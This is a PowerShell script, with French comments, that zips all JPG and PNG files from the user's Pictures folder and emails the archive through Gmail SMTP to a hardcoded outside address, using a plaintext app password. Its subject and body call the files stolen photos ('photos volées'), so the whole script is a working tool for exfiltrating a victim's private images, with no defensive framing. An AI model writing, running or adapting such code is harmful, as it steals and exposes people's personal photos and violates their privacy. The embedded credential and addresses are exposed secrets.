# send_photos.ps1

$dest = "$env:PUBLIC\photos.zip"
$sourcePattern = @("$env:USERPROFILE\Pictures\*.jpg", "$env:USERPROFILE\Pictures\*.png")

$EmailFrom = "marouanefreelance1@gmail.com"
$EmailTo   = "marouanemessafri1@gmail.com"
$Subject   = "Photos volées"
$Body      = "Voici les photos volées."
$SMTPServer = "smtp.gmail.com"
$SMTPPort   = 587   # Port recommandé pour STARTTLS

# === MOT DE PASSE D'APPLICATION ===
$AppPasswordPlain = "lshchvrcwqsnnjjb"   # Remplace ici par ton mot de passe d'application Gmail
$SecPassword = ConvertTo-SecureString $AppPasswordPlain -AsPlainText -Force
$NetCred = (New-Object System.Management.Automation.PSCredential($EmailFrom, $SecPassword)).GetNetworkCredential()

# Compression (écrase si existe)
try {
    Compress-Archive -Path $sourcePattern -DestinationPath $dest -Force
    Write-Host "Archive créée: $dest"
} catch {
    Write-Host "Erreur lors de la compression : $($_.Exception.Message)"
    exit 1
}

# Attendre que le fichier soit prêt (max 15s)
$wait = 0
while ($wait -lt 15) {
    Start-Sleep -Seconds 1
    if (Test-Path $dest) {
        try {
            $fs = [System.IO.File]::Open($dest, 'Open', 'Read', 'None')
            $fs.Close()
            break
        } catch {
            # fichier verrouillé, attendre
        }
    }
    $wait++
}
if (-not (Test-Path $dest)) {
    Write-Host "Fichier d'archive non trouvé après attente."
    exit 1
}

# Envoi par SmtpClient avec STARTTLS
try {
    $smtp = New-Object System.Net.Mail.SmtpClient($SMTPServer, $SMTPPort)
    $smtp.EnableSsl = $true          # STARTTLS
    $smtp.DeliveryMethod = [System.Net.Mail.SmtpDeliveryMethod]::Network
    $smtp.Credentials = $NetCred

    $mail = New-Object System.Net.Mail.MailMessage($EmailFrom, $EmailTo, $Subject, $Body)
    $mail.Attachments.Add((New-Object System.Net.Mail.Attachment($dest)))

    Write-Host "Tentative d'envoi sur ${SMTPServer}:${SMTPPort} ..."
    $smtp.Send($mail)
    Write-Host "Email envoyé avec succès (port $SMTPPort)."
} catch {
    Write-Host "Erreur lors de l'envoi : $($_.Exception.Message)"
    exit 1
}
